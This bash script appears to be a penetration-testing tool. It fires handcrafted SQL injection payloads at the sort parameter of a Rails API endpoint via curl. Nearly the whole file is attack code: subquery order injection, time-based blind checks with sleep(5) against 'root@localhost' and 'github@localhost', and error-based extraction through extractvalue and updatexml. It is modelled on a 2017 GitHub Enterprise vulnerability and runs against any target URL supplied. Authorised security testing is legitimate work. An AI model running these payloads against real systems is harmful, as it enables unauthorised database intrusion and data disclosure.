#!/bin/bash
#
# manual_rails_sqli.sh
#
# Manual Rails SQL Injection Testing - 100% Manual, No Scanners
# Tests Rails ActiveRecord order() SQL injection using curl
#
# Usage:
#   ./manual_rails_sqli.sh <BASE_URL> <endpoint> <param> [access_token]
#   ./manual_rails_sqli.sh http://target.com /api/v3/users sort
#   ./manual_rails_sqli.sh http://target.com /api/v3/organizations/1/pre-receive-hooks sort <token>
#
# Compliance: Manual testing only - uses curl, no automated scanners
# Based on GitHub Enterprise SQL Injection (Orange Tsai, 2017)

set -e

BASE_URL="$1"
ENDPOINT="$2"
PARAM="$3"
ACCESS_TOKEN="$4"
EMAIL="${EMAIL:-test@example.com}"

if [ -z "$BASE_URL" ] || [ -z "$ENDPOINT" ] || [ -z "$PARAM" ]; then
    echo "Usage: $0 <BASE_URL> <endpoint> <param> [access_token]"
    echo "Example: $0 http://target.com /api/v3/users sort"
    exit 1
fi

TIMESTAMP=$(date +%Y%m%d_%H%M%S)
RESULTS_DIR="rails_sqli_results_${TIMESTAMP}"
mkdir -p "$RESULTS_DIR"

echo "============================================================"
echo "Manual Rails SQL Injection Testing"
echo "============================================================"
echo "Target: $BASE_URL"
echo "Endpoint: $ENDPOINT"
echo "Parameter: $PARAM"
if [ -n "$ACCESS_TOKEN" ]; then
    echo "Access Token: ${ACCESS_TOKEN:0:8}..."
fi
echo ""
echo "[*] MANUAL TESTING - No automated scanners"
echo "    Based on GitHub Enterprise SQL Injection"
echo "    Using curl with handcrafted payloads"
echo ""

# Build base URL with token
if [ -n "$ACCESS_TOKEN" ]; then
    BASE_PARAMS="access_token=${ACCESS_TOKEN}"
else
    BASE_PARAMS=""
fi

# Test basic order injection
echo "[*] Testing basic order injection..."
BASIC_PAYLOADS=(
    "id,(select 1)"
    "id,(select 1 from information_schema.tables limit 1,1)"
)

for payload in "${BASIC_PAYLOADS[@]}"; do
    encoded=$(printf '%s' "$payload" | jq -sRr @uri)
    if [ -n "$BASE_PARAMS" ]; then
        url="${BASE_URL}${ENDPOINT}?${BASE_PARAMS}&${PARAM}=${encoded}"
    else
        url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
    fi
    
    echo "  → Testing: $payload"
    curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualRailsSQLi/1.0" \
        -H "Accept: application/vnd.github.eye-scream-preview" \
        -H "X-Candidate-Email: $EMAIL" \
        "$url" > "${RESULTS_DIR}/basic_$(date +%s).txt" 2>&1 || true
    sleep 1
done

# Test time-based blind SQL injection
echo ""
echo "[*] Testing time-based blind SQL injection..."
TIME_PAYLOAD="id,if(user()='root@localhost',sleep(5),user())"
encoded=$(printf '%s' "$TIME_PAYLOAD" | jq -sRr @uri)

if [ -n "$BASE_PARAMS" ]; then
    url="${BASE_URL}${ENDPOINT}?${BASE_PARAMS}&${PARAM}=${encoded}"
else
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
fi

echo "  → Testing time-based payload (should delay ~5 seconds if vulnerable)"
start=$(date +%s)
curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
    -H "User-Agent: ManualRailsSQLi/1.0" \
    -H "Accept: application/vnd.github.eye-scream-preview" \
    -H "X-Candidate-Email: $EMAIL" \
    --max-time 10 \
    "$url" > "${RESULTS_DIR}/time_based_$(date +%s).txt" 2>&1 || true
end=$(date +%s)
elapsed=$((end - start))

if [ $elapsed -ge 4 ]; then
    echo "    [CRITICAL] Time-based SQL injection detected! (delay: ${elapsed}s)"
else
    echo "    [*] Response time: ${elapsed}s (no significant delay)"
fi

# Test error-based SQL injection
echo ""
echo "[*] Testing error-based SQL injection..."
ERROR_PAYLOADS=(
    "id,extractvalue(1,concat(0x7e,version(),0x7e))"
    "id,updatexml(1,concat(0x7e,user(),0x7e),1)"
)

for payload in "${ERROR_PAYLOADS[@]}"; do
    encoded=$(printf '%s' "$payload" | jq -sRr @uri)
    if [ -n "$BASE_PARAMS" ]; then
        url="${BASE_URL}${ENDPOINT}?${BASE_PARAMS}&${PARAM}=${encoded}"
    else
        url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
    fi
    
    echo "  → Testing: ${payload:0:50}..."
    curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualRailsSQLi/1.0" \
        -H "Accept: application/vnd.github.eye-scream-preview" \
        -H "X-Candidate-Email: $EMAIL" \
        "$url" > "${RESULTS_DIR}/error_$(date +%s).txt" 2>&1 || true
    sleep 1
done

# Test GitHub Enterprise specific pattern
echo ""
echo "[*] Testing GitHub Enterprise vulnerability pattern..."
GHE_PAYLOAD="id,if(user()='github@localhost',sleep(5),user())"
encoded=$(printf '%s' "$GHE_PAYLOAD" | jq -sRr @uri)

if [ -n "$BASE_PARAMS" ]; then
    url="${BASE_URL}${ENDPOINT}?${BASE_PARAMS}&${PARAM}=${encoded}"
else
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
fi

echo "  → Testing GitHub Enterprise pattern"
start=$(date +%s)
curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
    -H "User-Agent: ManualRailsSQLi/1.0" \
    -H "Accept: application/vnd.github.eye-scream-preview" \
    -H "X-Candidate-Email: $EMAIL" \
    --max-time 10 \
    "$url" > "${RESULTS_DIR}/ghe_pattern_$(date +%s).txt" 2>&1 || true
end=$(date +%s)
elapsed=$((end - start))

if [ $elapsed -ge 4 ]; then
    echo "    [CRITICAL] GitHub Enterprise pattern detected! (delay: ${elapsed}s)"
fi

echo ""
echo "[*] Manual testing complete"
echo "[*] Results saved to: $RESULTS_DIR"
echo ""
echo "Next steps:"
echo "  1. Manually review each response file"
echo "  2. Check for SQL error messages"
echo "  3. Check response times (delays indicate time-based SQLi)"
echo "  4. Check HTTP status codes (500 may indicate SQL errors)"
echo "  5. Document findings manually"



